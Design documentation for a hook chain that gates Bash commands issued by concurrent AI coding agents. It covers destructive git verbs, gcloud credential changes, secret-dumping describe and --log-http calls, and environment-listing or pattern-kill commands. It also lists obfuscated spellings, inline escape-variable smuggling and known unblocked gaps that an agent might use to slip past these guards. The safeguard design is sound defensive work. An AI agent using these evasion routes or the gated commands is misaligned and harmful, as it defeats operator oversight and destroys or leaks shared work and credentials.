# The PreToolUse Bash Gate Chain

> **Part of the gate-chain product**, the second product this repository installs on its own
> ([getting started](../getting-started.md)). Since 2026-10-27 the author's own setup runs the **Lane Control
> Plane** for lanes and review: it is an external package, credited in the README, and none of its files are in this
> repository ([what it is](../lane-control-plane/README.md), our changes to it,
> and the [runtime map](../runtime-map.md), which names every installed file and who owns it). Of the gate-chain
> product's hooks, three safety hooks are still wired in that setup.

**Module:** `~/.claude/hooks/pretooluse_bash.py` (dispatcher) plus the gate modules it imports:
`block_branch_ops.py`, `block_head_overwrite.py`, `block_gcloud_identity.py`, `block_unscoped_commit.py`,
`check_staged_scope.py`, `precommit_review_gate.py`, `file_claims.py`, `gh_issue_close_gate.py`,
`protected_board_guard.py`, `churn_tracker.py`, the never-blocking `issue_create_observer.py`, and the shared
library `_lib.py`. Gates 2b and 3c live inside `pretooluse_bash.py` itself.

## The rule

Every Bash command goes to one `PreToolUse` hook, `hooks/bash_gate.sh`. That shell shim is a fast
path: it exits at once, without starting Python, for a command that matches none of its patterns,
and `CSA_DISABLE_HOOKS=1` skips the whole chain. Any command a gate could act on is handed to one
dispatcher, `hooks/pretooluse_bash.py`, before it executes. The dispatcher runs a fixed list of
gates in a fixed order, and the first gate that says "block" wins. The gates deny the operations
this runtime reserves for the human operator or makes conditional:

- destructive git state changes (`checkout`, `stash`, `reset`, `rebase`, `restore`, `clean`), branch
  deletion and bulk staging (gates 1 and 2);
- a historical git blob redirected over its own path (gate 1b);
- gcloud identity changes, unmasked describe/list output of secret-bearing resources, and
  `--log-http` (gate 1c);
- a commit made through the `scripts/safe_commit.py` wrapper, which runs git itself and so used to
  skip gates 3, 3b, 3c and 4 (gate 2b);
- a commit that does not name its own paths, uses a bulk pathspec, or sweeps past the file-count and
  top-directory limits (gate 3);
- a commit whose exact content has no recorded review (gate 3b);
- a pathspec commit while `.pre-commit-config.yaml` has uncommitted edits, which pre-commit would
  fail anyway (gate 3c);
- a commit that contends with another live agent's claim (gate 4);
- an issue close that cites a commit that does not exist or has not reached the environment the
  close claims (gate 5);
- adding an item to a protected project board (gate 5b).

Four properties hold across the whole chain:

- **Eleven gates, ten that can block.** The gates are 1, 1b, 1c, 2, 3, 3b, 3c, 4, 5, 5b and 6. Gate
  6 (`churn_tracker`) is a pure observer. A separate observer, `issue_create_observer`, runs on
  every command that reaches the dispatcher; it is not one of the eleven and can never block. Gate
  2b (`block_commit_wrapper`) is a second check in gate 2's slot and is not counted separately, so
  the eleven/ten count (the contract's gate paragraph: `CLAUDE.md` §7; text in
  `knowledge/contract/07_git_discipline_hard_enforced.md`) stays as written.
- **Enforcement is a switch.** A gate denies only when enforcement is on (see "Enforcement-state
  mechanics: `enforcing()`"). Otherwise it records what it would have denied and lets the command
  through.
- **Failure is open by default.** A crashing or confused gate allows the command, because a broken
  safety hook must never be worse than no hook. A short, named list of cases fails closed instead
  (see "Fail-closed vs. fail-open").
- **Escape hatches are narrow.** Only gates 1, 1b, 1c and 2 can be overridden, with one environment
  variable set in the hook's own process and never in the command text. Every other gate has at most
  its own rollback lever.

The rest of this page is the mechanics, gate by gate. The main dated corrections and fix-round
narratives are collected, word for word, in the History section at the end. Short provenance tags (a
date, an issue number or a fix-round label beside the rule it explains) stay inline.

## The problem this solves

This runtime routinely runs many Claude Code agents/sessions against the *same* git working
tree at once (see `CLAUDE.md` §2: "Assume other agents are editing the tree — right now"). Left
alone, an LLM agent can and will:

- Run a destructive git state-mutation (`checkout`, `reset --hard`, `stash`) that wipes another
  agent's uncommitted work, because it misjudged unfamiliar files as unrelated debris rather than
  a peer's in-flight edit.
- `git add -A` / `git commit -a` and sweep up files it never meant to touch, landing someone
  else's unrelated, half-finished edit in its own commit.
- Commit a large, unscoped diff that's impossible to review or revert independently.
- Land a commit nobody has actually reviewed, because "I'll review it after" quietly never
  happens under time pressure.
- Close a GitHub issue with a fabricated "fixed by \<sha\>" claim, or claim a fix "deployed to
  prod" when it only reached staging.

`bash_gate.sh` is the single `PreToolUse:Bash` hook registered in `settings.json`. It hands any
command a gate could act on to one Python dispatcher, `pretooluse_bash.py`, which mechanically blocks
(or, in log-only mode, just logs) the operations this runtime has decided are reserved for the human
operator or must satisfy specific preconditions first. The dispatcher replaced three separately-spawned
bash guards with one Python process that reads the hook event once and runs each gate's pure decision
function in a fixed order — cutting the
per-Bash-call overhead from three interpreter spawns (~135ms) to one (per the `pretooluse_bash.py` module docstring).

## Architecture: fast path, dispatcher, shared library

- `bash_gate.sh` is a cheap shell fast-path: a Bash command that matches none of its patterns
  costs essentially nothing — the Python dispatcher isn't even spawned, and `CSA_DISABLE_HOOKS=1` makes both
  `settings.json`'s command and `bash_gate.sh` exit before anything else runs. The patterns are `git`,
  `gcloud`, `safe_commit` (the commit wrapper, gate 2b), `pgrep`, `/environ` and the `ps` command word (gate 1d), `pkill`/`killall` in the spellings the shim reads (quote and backslash splits, ANSI-C `$'..'` and locale `$".."` quotes, a line continuation, any case, a word built from a substitution, a variable or a `${..:-..}` / `${..:+..}` / `${../../..}` expansion), and `kill` together with `pidof`, `lsof`, `xargs`, a `-1` / `-00` / `-01` operand or a `$((` / `$[` arithmetic expansion (gate 1d kill arm, OtherApp #nnnn), the literal inline escape-variable name, and narrow arms for `gh issue close`, `gh issue create`
  (which also covers `gh_issue.sh create`) and the protected-board-add shapes;
  and one arm for a program word the shell builds: a payload that holds a `$` or a backtick AND a guarded git subcommand word
  (reset, checkout, switch, stash, rebase, worktree, restore, clean, push, commit, branch, add, or a landing verb: merge, pull,
  revert, read-tree, update-ref, commit-tree, symbolic-ref, cherry-pick, `am`) is dispatched even with no literal `git`
  (`$G reset --hard`, `{gi${x}t,reset,--hard,HEAD}`, `G=gi; ${G}t merge x`), so gates 1 and 2c read it; the header of `bash_gate.sh`
  explains each arm and `hooks/tests/test_bash_gate_patterns.sh` pins the set.
- `pretooluse_bash.py` is the actual dispatcher. It reads the hook JSON payload from stdin once
  (`_lib.read_event()`), then calls each gate's **pure** decision function in order, short-
  circuiting on the first block (`resolve_block()` in `pretooluse_bash.py`).
- `_lib.py` is the shared, dependency-free library every hook module imports: JSON event
  parsing, the `enforcing()` resolver, the canonical deny-object emitter, the append-only
  `~/.claude/.enforcement/log.jsonl` logger, and the git command tokenizer
  (`git_segments()`/`_split_segments()`/`_strip_git_globals()`) that every gate below builds its
  decision on (see the `_lib.py` module docstring). `git_segments()` reads each segment through the
  shared `unwrap_command()` (control words, `ENV=val`, and the `env`/`sudo`/`nice`/`timeout`/`stdbuf`/
  `time`/`command`/`exec`/`nohup`/`builtin`/`ionice`/`npx` wrappers with their option values, read the
  way getopt does; and, since #nnnn part c, the launchers `caffeinate`, `script` (its `-c/--command` body is read
  as a `sh -c` command), `setsid`, `unbuffer`, `taskset` and `chrt`, which also drop their positional operand
  (`script FILE`, `taskset MASK`, `chrt PRIORITY`) and are read STRICTLY: a flag outside the launcher's known tables
  is unknown, could take a value, and fails closed by surfacing every later non-flag word as a command, so
  `chrt --made-up 5 git stash` still reads as `git stash`; `exec -c`/`-l`/`-cl` are exec's own boolean flags) and `nested_command()` (`bash|sh|zsh|dash|ksh -c`/`-lc` bodies, `eval`, `xargs` after
  its options, `env -S`), to depth 3; deeper nesting that mentions git is the untokenizable sentinel.
  Gates 1, 2, 1d and 7 use both helpers, and gate 2b reads a nested body through `nested_command()`
  united with its own here-string and heredoc extractors (#nnnn), so `env git stash`, `sudo -u ci git stash`,
  `bash -c 'git stash'`, `eval git stash` and `xargs git stash` are denied like `git stash` (#nnnn;
  before it gates 1 and 2 saw only `ENV=val` prefixes and allowed each of these silently). The NAME in
  `coproc NAME { git stash; }` is dropped by `unwrap_command()` (#nnnn; a name only before a compound
  command, so `coproc NAME git stash`, which runs a program called NAME, still hides nothing).

Every gate module exposes a **pure decision function** — no I/O, no env reads, easily unit
tested — plus a thin `main()` that resolves environment policy (log-only vs. enforcing,
escape hatch, master-off) and emits/logs the result. `pretooluse_bash.py` calls the pure
decision functions directly rather than shelling out to each module's own `main()`, which is
what makes the single-spawn consolidation possible.

One Bash command's path through the chain:

```mermaid
flowchart TD
  B["a Bash command"] --> S{"hooks/bash_gate.sh<br/>matches a pattern?"}
  S -- no --> RUN["the command runs,<br/>no Python started"]
  S -- yes --> D["hooks/pretooluse_bash.py<br/>reads the event once"]
  D --> O["issue_create_observer.py<br/>observes, never blocks"]
  D --> G["the gates in fixed order,<br/>first block wins"]
  G -- "a gate blocks" --> E{"enforcing() in _lib.py?"}
  E -- yes --> DENY["deny"]
  E -- no --> LOG["logged to .enforcement/log.jsonl"]
  G -- "no gate blocks" --> ASK["ask gates 7 and 8"]
  LOG --> ASK
  ASK -- "nothing to ask" --> RUN
```

## The gate order (first block wins)

The dispatcher's own module docstring is authoritative (see its "GATE ORDER" block); it currently
runs **eleven** gates in this order. Ten of them can block (1, 1b, 1c, 2, 3, 3b, 3c, 4, 5, 5b; the
blocking sub-row 2b, a second check in gate 2's slot, is not counted separately);
`churn_tracker` (gate 6) structurally cannot. The contract's gate paragraph (`CLAUDE.md` §7; text in
`knowledge/contract/07_git_discipline_hard_enforced.md`) states this same "ten blocking +
churn_tracker = eleven" count. Gates 7 and 8 are ASK gates (they emit `permissionDecision: "ask"`, never a
deny), are not part of that count, and run AFTER the first-block-wins chain: whenever no deny was actually
emitted (so also after a log-only would-block or an escape-allowed block; a gate-1/1c block that printed no
deny is itself one of the ask's reasons, #nnnn). Both are evaluated, and when both match ONE ask names
every reason. One hook run prints at most one decision object: `main()` calls
`_lib.arm_single_decision()` on entry, the first `emit_pretooluse_deny`/`_ask` wins, and the ask gates are
skipped once any decision was emitted (so a deny printed by a gate that then raised is never followed by an ask). A separate, unconditional, never-blocking OBSERVER call
(`issue_create_observer`, below the table) also runs on every `resolve_block()` invocation, besides
those eleven; it is not part of this "first block wins" ordering at all, since it can never
contribute a block. See its own section after Gate 6.

| # | Gate | Module | Fires on | Escapable? |
|---|------|--------|----------|------------|
| 1 | `block_branch_ops` | `block_branch_ops.py` | any Bash command | yes (git-state escape hatch) |
| 1b | `block_head_overwrite` | `block_head_overwrite.py` | any Bash command | yes (git-state escape hatch) |
| 1c | `block_gcloud_identity` | `block_gcloud_identity.py` | any Bash command (gcloud identity mutation OR an unmasked scheduler/run/functions describe/list OR --log-http) | yes (git-state escape hatch, reused) |
| 1d | `block_process_env_listing` | `block_process_env_listing.py` | a process listing that prints an environment or full command line: `pgrep -fl` / `-a`, `ps e` / `-E`, `/proc/<pid>/environ`; or a pattern kill: `pkill`, `killall`, `kill $(pgrep ...)`, `pgrep ... | xargs kill`, `kill -1` (sub-row in gate 1c's slot; OtherApp #nnnn, #nnnn) | no (global kill switch only; no per-gate lever) |
| 2 | `block_unscoped_commit` | `block_unscoped_commit.py` | any Bash command | yes (git-state escape hatch) |
| 2b | `block_commit_wrapper` | inside `pretooluse_bash.py` | a command that RUNS `scripts/safe_commit.py` (sub-row of gate 2; runs after gates 1 to 2, before gate 3) | no (global kill switch only; no per-gate lever) |
| 2c | `land_door_gate` | `land_door_gate.py` | in a `lane.land_mode: local_merge` repo, a typed git landing verb on the base branch (merge, pull, revert -m, read-tree -u/-m/--reset, update-ref on the base, commit-tree, symbolic-ref HEAD, cherry-pick, am; `--continue` forms everywhere); runs after gate 2b, before gate 3; backstopped at the ref level by the `reference-transaction` hook | no per-gate git-state hatch (lever `CSA_NO_LAND_DOOR=1`) |
| 3 | `check_staged_scope` | `check_staged_scope.py` | a writing `git commit` | no |
| 3b | `precommit_review_gate` | `precommit_review_gate.py` | a writing `git commit` | no (own rollback lever only) |
| 3c | `dirty_precommit_config` | inside `pretooluse_bash.py` | a *pathspec* `git commit` | no (own rollback lever only) |
| 4 | `file_claims` | `file_claims.py` | a writing `git commit` | no |
| 5 | `gh_issue_close_gate` | `gh_issue_close_gate.py` | `gh issue close ...` | no |
| 5b | `protected_board_guard` | `protected_board_guard.py` | an attempt to ADD an item to a protected GitHub Projects (v2) board | no |
| 6 | `churn_tracker` | `churn_tracker.py` | a writing `git commit` (only reached if nothing above blocked) | never blocks (pure observer) |
| 7 | `outward_action_gate` | `outward_action_gate.py` | push, PR open and merge judged by their target (`protected_target_ask`: one into a protected branch, or one whose target cannot be read, asks; one into a working branch does not) / `git branch` create-rename-move-force-track (listing stays free; replaced the blanket `Bash(git branch:*)` ask rule 2026-10-22) / `git filter-branch` / `gh issue delete` / mutating `gh api` (flag values are consumed, never read as the endpoint, method or GraphQL marker; only a `repos/<o>/<r>/(issues|labels)` endpoint is exempt, #nnnn) / release / workflow run / deploy / gcloud identity / gcloud run services-revisions-jobs, projects and secrets delete, secrets versions destroy / `firebase firestore:delete` / `bq rm` / pushing wrappers, in the shapes the tokenizer sees (`git -C`, `cd &&`, `ENV=`, `bash -c` and shell option values, `eval`, `xargs` with its option values, `sudo`/`env`/`nice`/`timeout`/`stdbuf`/`time`/`exec -a`/`caffeinate`/`script`/`setsid`/`unbuffer`/`taskset`/`chrt`/`npx` with their option values and unambiguous long prefixes (the shared `_lib.unwrap_command()`; nesting past depth 3 asks on any raw outward verb, #nnnn), `npx -c`/`env -S` bodies, `npx pkg@version`, gh flags and gcloud flag values before or between command words); NOT `git $x`, `git $(echo push)`, `make deploy`, `npm run deploy`, `bash scripts/deploy.sh`, `curl -X POST .../merges`, `git send-email`, or any non-playwright MCP send tool (OtherApp #nnnn) | returns **ask** in the main session and a **deny** in a subagent (a subagent cannot answer a prompt); runs whenever no deny was emitted (own kill switch `CSA_NO_OUTWARD_ASK=1`, main-session ask only: a subagent is still denied, and a protected-target ask is never suppressed) |
| 8 | `write_gate_bash` (+ `write_gate` for Edit/Write/NotebookEdit/MultiEdit) | `write_gate_bash.py` | a Bash write (redirect in any spelling, `tee`, `cp`/`mv`/`install`/`ln`, `rm`/`unlink`/`truncate`/`git rm`, `sed -i`, `perl -i`, `dd of=`, `find -exec`/`-delete`, python `open(..,'w')`, a repo copy of `sync_agent_rules.py` without `--check`) to a governed path | returns **ask** in the main session and a **deny** in a subagent (a subagent cannot answer a prompt); the Bash half is ON whenever `~/.claude/.write_gate_on` exists (`write_gate.active()`; hook registration is NOT required for it, only the Edit/Write gate and the SessionStart report/snapshot need `settings.json`); unattended, an ask acts as deny; runs whenever no deny was emitted, EVEN WHEN gate 7 asks (one ask names both reasons); bypass is operator-only: `CSA_NO_WRITE_GATE=1` or remove the marker (announced at the next SessionStart) |

### Gate 1 — `block_branch_ops`: forbidden state-mutating verbs

**File:** `hooks/block_branch_ops.py`. **Pure core:** `decision(command) -> (block, reason)`.

Blocks the git subcommands that can destroy another agent's uncommitted work or rewrite branch
state, none of which an autonomous agent should ever need:

- **State verbs** (`STATE_VERBS` in `block_branch_ops.py`): `checkout`, `switch`, `stash`,
  `reset`, `rebase`, `worktree`, `restore`, `clean`.
  - `worktree` and `restore` are **narrower carve-outs**, not blanket-blocked (added
    2026-08-28): `git worktree list/prune/repair` are allowed (never-mutating or safe recovery;
    `add`/`remove`/`move` stay blocked) (the `worktree` branch of `_evaluate_git_argv()` in `block_branch_ops.py`), and
    `git restore --staged`/`-S` with no `--worktree`/`-W` flag is allowed because it only
    rewrites the *index*, never the working tree — the working-tree form of `restore` is the
    modern spelling of the already-blocked `checkout --` and stays blocked
    (the `restore` branch of `_evaluate_git_argv()`).
- `git branch -d`/`-D`/`--delete` (branch deletion).
- `git add -A`/`--all`/`-u`/`--update`/`.`/`:/'` (bulk staging, including combined short flags
  like `-Au`).
- `git commit -a`/`-am`/`--all` (auto-stage-all commit).

**Why `restore`/`clean` are blocked at all (2026-08-28 addition):** `CLAUDE.md` §2 documents a
real incident the same night these were added — three concurrent interactive sessions sharing
one tree repeatedly clobbered each other's uncommitted work, once through an agent misjudging a
peer's legitimate in-progress edit as unmarked foreign drift. `restore` (working-tree form) and
`clean` are, respectively, the modern spelling of `checkout --` and an outright deletion of
untracked files — both destructive in exactly that way, and neither had been in `STATE_VERBS`
before. The comment in the module is explicit that this closes *one* path in that class, not the
whole class: `git rm -f`, `checkout-index -f`, `sparse-checkout set`, and `apply -R` remain
unblocked (module docstring of `block_branch_ops.py`).

**Parse-ambiguity fails closed:** if a git segment can't be tokenized (`shlex.split` fails on
unbalanced quoting) but the raw string still contains the word "git", it's treated as a block
candidate rather than silently allowed (`_evaluate_git_argv()` in `block_branch_ops.py`, acting on the `untokenizable` sentinel that `git_segments()` in `_lib.py` emits).

**Escape hatch (shared by gates 1, 1b, 1c and 2):** `CSA_ALLOW_GIT_STATE_OPS=1` set in the *hook's own
process environment* waives the deny (for gates 1 and 1c the main session still asks and a subagent is
denied, since no settings ask rule backs them any more, #nnnn) — but the literal string `CSA_ALLOW_GIT_STATE_OPS`
appearing anywhere *inside the command text itself* is a block under enforcement
(`inline-escape-var-forbidden`; logged and allowed in log-only mode) that the escape hatch can never rescue, precisely so an agent
can't smuggle its own bypass into a command string (`ESCAPE_VAR` and `decision()` in `block_branch_ops.py`). The hook reads the variable from its own process environment on every call, so while it is set in the
environment Claude Code was launched with it lets through every such block, not one. Contract 07
(`knowledge/contract/07_git_discipline_hard_enforced.md`) calls it a deliberate, operator-scoped override:
an operator sets it for one command and unsets it. It is not meant as a standing bypass.

### Gate 1b — `block_head_overwrite`: a historical blob redirected over its own path

**File:** `hooks/block_head_overwrite.py`. **Pure core:** `decide(event) -> Decision`.

Blocks one specific destructive shape: `git show <ref>:<path> > <path>`, or `git cat-file -p
<ref>:<path> > <path>` (also with `>>`, `>|` or an fd-qualified redirect), where the redirect
destination resolves to the SAME path the blob was read from. That overwrites the working-tree file
with a historical version and destroys any uncommitted, never-staged work in it; unstaged content
leaves no blob in git, so nothing can recover it. Added 2026-09-05 after a real data-loss incident
(GH #nnnn).

It is not a `git` subcommand block. `show` and `cat-file` are ordinary reads and are correctly
absent from gate 1's `STATE_VERBS`; the destructive act is the shell redirect. Detection therefore
scans the raw command text with two regexes (`_GIT_SHOW_INVOKE_RE` finds the invocation and its
`<ref>:<path>`, `_REDIRECT_OP_RE` finds every redirect operator after it) instead of reusing the
shared git tokenizer, which treats a bare `|` or `&` as a segment separator and would tear `>|` and
`2>&1` redirects in half.

Deliberately narrow: a redirect to a DIFFERENT path (`git show HEAD:foo.py > foo.py.bak`) is
allowed. Out of scope by design, because each is undecidable from static text: dynamic expansion of
the destination or ref (`$VAR`, `$(...)`, backticks, brace expansion), `eval`/`source`-wrapped
commands, `exec`-scoped redirects, and pipes into writer tools (`| tee`, `| dd of=`, `| sponge`).

The escape hatch and the inline-tripwire are gate 1's (`CSA_ALLOW_GIT_STATE_OPS`; the literal inside
the command text is denied). Unlike gates 1 and 2, parse ambiguity fails OPEN here.

### Gate 1c — `block_gcloud_identity`: forbidden gcloud identity mutations (#nnnn) + unmasked secret-bearing describes (#nnnn)

**File:** `hooks/block_gcloud_identity.py`. **Pure core:** `decision(command) -> (block, reason)`
(same shape as gate 1's `block_branch_ops.decision()`).

Added 2026-09-13. `gcloud config`/`gcloud auth`'s active account and
`~/.config/gcloud/application_default_credentials.json` (ADC) are **machine-wide** state — exactly
one of each on the machine, shared by every concurrently-running agent session — the identical
hazard shape gate 1 already protects for the shared git working tree. An agent that mutates either
silently re-identifies every *other* live session's next `gcloud`/ADC-consuming call, with no
per-session isolation.

Blocks, unconditionally (none of these carries a per-command scoping form that leaves the ambient
identity untouched):

- `gcloud config set account <val>` / `gcloud config set core/account <val>` (`account` and
  `core/account` name the same property).
- `gcloud config configurations activate <name>` (switches the active named configuration, whose
  properties include `account`).
- `gcloud auth activate-service-account ...` — gcloud's own `--help` documents activation here as
  unconditional ("Credentials will also be activated... similar to running gcloud config set
  account"), so there is no flag that scopes this to one invocation; denied outright rather than
  gated on a flag that doesn't exist.
- `gcloud auth application-default login ...` — overwrites the shared ADC file at its well-known
  location; no scoping flag suppresses this.
- `gcloud auth login ...` **without** `--no-activate` — a bare `gcloud auth login` sets the active
  account exactly like `config set account` would; `--no-activate` is gcloud's own documented way
  to authorize without becoming the ambient identity, so its presence is what allows the command
  through.
- `gcloud auth login ... --update-adc` **regardless of `--no-activate`** — `--update-adc` writes
  the shared ADC file (gcloud's own `--help`: "Any credentials previously generated by gcloud auth
  application-default login will be overwritten"), the exact mutation `auth-application-default-
  login` above already blocks outright, reachable via a second verb; `--no-activate` only
  suppresses the active-account change, never the ADC write, so it does not authorize this flag.
- `gcloud config configurations create <name>` **without** `--no-activate` — gcloud activates a
  freshly created configuration by default (its own `--help`: "--activate ... Enabled by default,
  use --no-activate to disable"), the same active-configuration switch `config configurations
  activate` above already blocks, reachable via `create`.
- `gcloud config unset account <val>` / `gcloud config unset core/account <val>` — reaches the
  identical mutation `config set account` performs, by **deletion** instead of assignment (gcloud's
  own `--help`: "By default, unsets the property in your active configuration only" — the same
  active-configuration scope `set` mutates).
- `gcloud auth revoke [ACCOUNTS...] [--all]` — with no account given, gcloud's own `--help`: "If no
  account is specified, this command revokes credentials for the currently active account,
  effectively logging out of that account" — the same re-identification `config set account`
  performs, reached by deleting the credential instead of reassigning it. With an explicit account
  or `--all`, it still removes that account's locally-cached credential from the shared credential
  store outright, with no scoping flag limiting the removal to the caller's own session; denied
  unconditionally, mirroring `auth-activate-service-account`'s identical "no scoping flag exists"
  posture.
- `gcloud auth application-default revoke` — deletes the shared ADC file outright (gcloud's own
  `--help`: "deletes the local credential file"), the same well-known machine-wide path
  `auth-application-default-login` is blocked for overwriting, now reached by deletion; no scoping
  flag exists.
- Every verb above **also under an `alpha`/`beta` release-track prefix** (`gcloud alpha config set
  account ...`, `gcloud beta auth login`, ...) — gcloud exposes the identical command surface one
  path element later under either track (verified against the real installed CLI: `gcloud alpha
  config set --help` / `gcloud beta auth login --help` both resolve to the same command as their
  non-prefixed form). A leading `alpha`/`beta` path element is stripped before every verb match, so
  the track prefix can never mask a blocked verb.
- A shell redirect/`cp`/`mv`/`tee` that writes
  `~/.config/gcloud/application_default_credentials.json` directly — the same class of
  filesystem-level bypass gate 1b already treats as equally real and equally dangerous as the
  git-native verb it parallels. This includes the directory-destination form with **or without** a
  trailing slash (`cp SRC ~/.config/gcloud/` and `cp SRC ~/.config/gcloud` both keep the source's
  own `application_default_credentials.json` basename at the destination) whenever the
  destination's own basename carries no `.`-extension (distinguishing an existing-directory
  destination from a genuine renamed-file destination).

Allows the sanctioned per-invocation scoping forms #nnnn asks every session to use instead:
`gcloud --account=<val> <cmd>` (any position), `--impersonate-service-account=<val>`,
`CLOUDSDK_CORE_ACCOUNT=<val> gcloud <cmd>` (a per-process env override), `gcloud auth list`, and
`gcloud config get-value account` — plus every other read-only/non-identity gcloud subcommand.

**Also blocks unmasked secret-bearing describes (issue #nnnn).** A default `gcloud
scheduler jobs describe` prints the job's full representation to stdout, including
`httpTarget.headers` VERBATIM. A header value such as `X-Scheduler-Key` is the secret itself, and
stdout is tool output the model reads. `run services describe`, `run jobs describe`, `run revisions
describe`, `run jobs executions describe`, `run jobs executions tasks describe` (env vars), `run
worker-pools describe`, `run worker-pools revisions describe`, `run configurations describe` (round
4 — the last three), `functions describe`, and `functions deploy` (round 4 — a mutating verb sharing
the same unmasked-full-dump default) all have the same shape.

So gate 1c also denies these `describe` verbs (and their `list` counterparts) unless the command
carries a field-PROJECTION `--format` -- `yaml(...)`, `json(...)`, `table(...)`, `value(...)` or
`csv(...)` -- whose field list is non-empty and where EVERY field is an exact, case-insensitive
match against a per-resource-family ALLOWLIST of known-safe leaf fields (round 2: a fail-closed
allowlist, not a substring blocklist -- a parent key like `httpTarget` or `spec` is denied even
though its own name contains no unsafe-looking substring, since gcloud prints that key's entire
subtree). **The `run-service` family also allows three exact Cloud Run networking annotation
leaves (#nnnn item 2, 2026-09-27):
`spec.template.metadata.annotations."run.googleapis.com/vpc-access-connector"`,
`..."run.googleapis.com/vpc-access-egress"` and `metadata.annotations."run.googleapis.com/ingress"`.
These are non-secret routing values that the infrastructure work (WS13a/13b) reads. A quoted key
must match exactly, case included (gcloud matches quoted keys case-sensitively, so a case variant
names a different annotation); the parent `annotations` map and every other annotation key stay
denied.** **One env value is readable (CAR-86, 2026-11-09): the IV send fence switch, on the
operator's approval of that one setting name and nothing else (D-151).** Three commands only, `run
services describe`, `run revisions describe` and `run jobs describe` (alpha and beta included), each
allow one exact field, `<container env path>.filter("name~^IV_PORTAL_SEND_FENCE_ENABLED\Z").extract(value)`,
where the path is `spec.template.spec.containers[0].env`, `spec.containers[0].env` and
`spec.template.spec.template.spec.containers[0].env` respectively, in any of the five projection
kinds (`value`, `json`, `yaml`, `table`, `csv`), each of which prints only that one value. gcloud's
`~` is its one case-sensitive operator (`=` and `:` match case-insensitively), `\Z` is used because
`$` also matches before a trailing newline, and `.extract(value)` prints the plain value alone (a
secret-backed entry of that name prints `None`, never its `valueFrom`). The field is matched exactly,
case included, and only as the projection's one field: beside any other field, an allowlisted one
included, it is denied. It is on no family's allowlist; the describe loop passes it for those three
verb groups alone (`_FENCE_ENV_VALUE_DESCRIBE_FIELDS`), so the same families' other commands, `run
services|revisions|jobs list` and `run configurations describe` (which shares the `run-service`
family), deny it. Every other env projection stays denied. Each of these is denied:
- no `--format` (`describe-unmasked-format`);
- a bare `--format=yaml`, `json` or `text` (`describe-unmasked-format`/`list-unmasked-format`);
- a projection naming a `.`/`*` wildcard, an empty field, or any field outside that family's
  allowlist -- including a parent key, e.g. `yaml(httpTarget)` or `yaml(spec)`
  (`describe-unmasked-format`/`list-unmasked-format`);
- `--flags-file` on a covered verb (`describe-flags-file`/`list-flags-file` -- a flags file can set
  `--format` unsafely with no `--format` token visible in the command this gate ever sees);
- 2+ `--format` tokens (`describe-multiple-format`/`list-multiple-format` -- gcloud applies the LAST
  one per argparse's own last-repeated-flag-wins behavior, and a single value can itself concatenate
  more than one projection -- this gate denies outright rather than trusting a parse of just one
  token).

The matching `list` verbs are allowed with no `--format` (their default table is a summary) or a
safe allowlisted projection; an explicit unsafe projection OR full-dump `--format` is denied the
same way as `describe` (`list-unmasked-format` -- not only a bare full-dump kind).

Separately, **`--log-http`** (when it resolves TRUTHY; the mitigation forms
`--log-http=false`/`=no`/`=0`/`--no-log-http` are explicitly ALLOWED) or **`CLOUDSDK_CORE_LOG_HTTP`
set ANYWHERE in the command** (`log-http-leaks-response`; a raw-text match across the whole command,
since `export CLOUDSDK_CORE_LOG_HTTP=1; gcloud ...` / `env CLOUDSDK_CORE_LOG_HTTP=1 gcloud ...`
reach the identical property from a DIFFERENT shell segment than the gcloud call) is denied on EVERY
gcloud verb this module evaluates, not only the scheduler/run/functions family -- it prints the full
HTTP response body to stderr regardless of `--format`, so a safe-looking masked format alongside
`--log-http` is still a leak. Also denied: **`gcloud config set log_http`/`core/log_http`**
(`config-set-log-http`; the PERSISTENT, machine-wide route to the identical leak, since this writes
the property into the active named configuration rather than scoping to one invocation. Its deny
message explains this persistent, machine-wide RESPONSE-LEAK mechanism rather than the
"re-identifies every peer session" phrasing of the identity-mutation reasons, because it is a
different hazard class even though both are machine-wide). Known remaining gap: a direct write of
`log_http` into `~/.config/gcloud/configurations/config_<name>` bypassing the `gcloud` CLI has no
argv shape for this gate to inspect.

The safe form to reach for is PER RESOURCE FAMILY, e.g. `gcloud scheduler jobs describe <job>
--format='table(name,schedule,state)'` for scheduler jobs, or `gcloud run services describe <svc>
--format='table(metadata.name,status.url)'` for Cloud Run services. The hint in a deny message is
built from the family of the segment that actually blocked (not a fixed scheduler example, and not
merely the first segment naming a covered verb), and the dispatcher passes the command through to
`_message_for` so an agent that follows the hint is not denied again. The module docstring and
`knowledge/gcloud_identity_is_machine_wide.md` carry the full per-family spec.

**Current coverage and limits (the settled result of the fix rounds recorded in History):**

- **Covered verb groups.** `_DESCRIBE_VERB_GROUPS` and `_LIST_VERB_GROUPS` in
  `block_gcloud_identity.py` are the authority: `scheduler jobs`, `run services`, `run jobs`, `run
  revisions`, `run jobs executions` (and `... tasks`), `run worker-pools` (and `... revisions`) and
  `functions` for both `describe` and `list`; `run configurations describe`; and `functions deploy`,
  a mutating verb that shares `describe`'s unmasked full-dump default. Each verb maps to a family in
  `_SAFE_LEAF_FIELDS` (`scheduler-job`, `run-service`, `run-job`, `run-revision`, `run-execution`,
  `function`, `run-worker-pool`), and a projection is safe only if every field is an exact match for
  that family.
- **Program-token match.** A segment counts as a gcloud call only when a program token (bare or
  path-suffixed, after any leading env assignments and `env`/`sudo`/`command`/`exec` wrappers) is
  `gcloud`. A command that merely names the module, a file called `gcloud.log` or a `pytest -k`
  selector is not a gcloud call. A segment that fails to tokenize and mentions the word falls back
  to a whole-word match, fail CLOSED.
- **Nested text.** `bash -c`, `eval`, here-strings, heredocs fed to a shell interpreter, `$(...)`
  and backtick spans are re-evaluated recursively, capped at depth 6
  (`_MAX_NESTED_EXTRACTION_DEPTH`). Every gcloud-shaped token in an argv is evaluated, and a
  truncated slice list denies rather than trusting a partial scan. Single-quoted spans and
  quoted-delimiter heredoc bodies that are not fed to an interpreter are skipped before scanning (an
  unterminated quote skips nothing, failing closed), so this runtime's own `gh issue comment --body
  "$(cat <<'EOF' ... EOF)"` idiom is not denied.
- **Group-level flags.** A flag such as `--region` before the verb on a `run` command cannot hide
  the verb path. A path that cannot be enumerated safely (too many unrecognized flags on a covered
  `run` describe/list) fails closed as `run-path-too-ambiguous`; the `--flag=value` spelling removes
  the ambiguity. A non-describe/list `run` verb such as `deploy` or `update` is never affected,
  whatever the flag count.
- **Environment and format overrides.** `CLOUDSDK_CORE_LOG_HTTP` and `CLOUDSDK_CORE_FORMAT` deny
  when ANY occurrence in the command is truthy; they are safe only when every occurrence is a
  removal or a falsy assignment. `gcloud config set log_http|core/log_http` and `format|core/format`
  are denied (`config-set-log-http`, `config-set-format`).
